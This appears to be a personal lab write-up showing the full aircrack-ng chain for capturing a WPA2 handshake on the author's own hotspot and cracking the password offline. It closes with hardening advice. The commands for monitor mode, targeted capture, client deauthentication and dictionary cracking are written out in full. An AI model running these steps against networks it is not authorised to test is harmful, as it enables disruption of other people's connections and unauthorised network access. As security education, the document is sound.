# WPA2 Handshake Capture & Offline Password Recovery

> **Lab project — performed exclusively on my own Wi-Fi network for educational purposes.**
> No third-party networks were accessed at any point. All sensitive values (BSSID, client MAC, password) are redacted.

A hands-on walkthrough of a full WPA2-PSK security assessment: from enabling
monitor mode on an external adapter, through 4-way-handshake capture, to offline
password recovery. The goal was to understand *why* weak Wi-Fi passwords fail and
how to defend against it.

---

## 🎯 Objective
Assess the strength of my own home Wi-Fi password by reproducing the standard
WPA2 attack chain end-to-end, then derive concrete hardening recommendations.

## 🧰 Environment & Tools
| Component | Detail |
|---|---|
| OS | Kali Linux (ARM64) running in UTM/QEMU on Apple Silicon |
| Wi-Fi adapter | ALFA AWUS036ACM — MediaTek MT7612U, dual-band, monitor + injection |
| Framework | Aircrack-ng suite (`airmon-ng`, `airodump-ng`, `aireplay-ng`, `aircrack-ng`) |
| Target | My own phone hotspot (WPA2-PSK, 5 GHz, channel 149) |

---

## 🔗 The attack chain

### 1. Adapter detection
The ALFA adapter is recognised as `wlan0` with the MediaTek MT7612U chipset.

![Adapter detected](screenshot_1_adapter.png)

### 2. Enable monitor mode
```bash
sudo airmon-ng check kill
sudo airmon-ng start wlan0
```
The adapter switches to monitor mode as `wlan0mon`.

![Monitor mode enabled](screenshot_2_monitor.png)

### 3. Reconnaissance
```bash
sudo airodump-ng --band abg wlan0mon
```
`--band abg` is required to scan 5 GHz, where the target AP lives (channel 149).

![Reconnaissance](screenshot_3_recon.png)

### 4. Targeted capture
```bash
sudo airodump-ng -c 149 --bssid <BSSID> -w capture wlan0mon
```

![Targeted capture](screenshot_4_capture.png)

### 5. Force a reconnection (deauth) to catch the handshake
```bash
sudo aireplay-ng --deauth 10 -a <BSSID> -c <CLIENT_MAC> wlan0mon
```
A connected client reconnects, and the 4-way handshake (EAPOL) is captured —
confirmed by the `WPA handshake` banner in airodump.

![Handshake captured](screenshot_5_handshake.png)

### 6. Offline password recovery
```bash
sudo aircrack-ng -b <BSSID> -w wordlist.txt capture-01.cap
```

![Key found](screenshot_6_keyfound.png)

---

## 🔍 Key findings
- A valid WPA2 handshake can be captured within **seconds** once a client is present.
- Password recovery speed depends entirely on **password complexity**, not on the
  encryption itself — WPA2 is sound; weak passwords are the failure point.
- A purely numeric / dictionary-style password is recovered trivially offline.
- A longer search space (e.g. an unknown 10-digit password = 10 billion combinations)
  quickly becomes infeasible on CPU and requires GPU acceleration (hashcat) — which is
  exactly why length and character variety matter.

## 🛡️ Hardening recommendations
1. Use a long passphrase (**15+ chars**, mixed types) — moves offline cracking from
   minutes to centuries.
2. Prefer **WPA3** (SAE) where supported — resistant to offline handshake cracking.
3. Disable **WPS**.
4. Avoid any password found in common wordlists (names, dates, phone numbers).

## 📚 What I learned
- The difference between **dictionary**, **brute-force**, and **mask** attacks, and
  when each is appropriate.
- Why capturing a handshake is passive-fast but cracking is the real cost — and how
  GPU/cloud rigs change that economics.
- The legal and ethical boundary: testing is only legitimate on **your own** systems
  or with **written authorization**.

---
*Author: Timur · Lab exercise · All sensitive values redacted.*
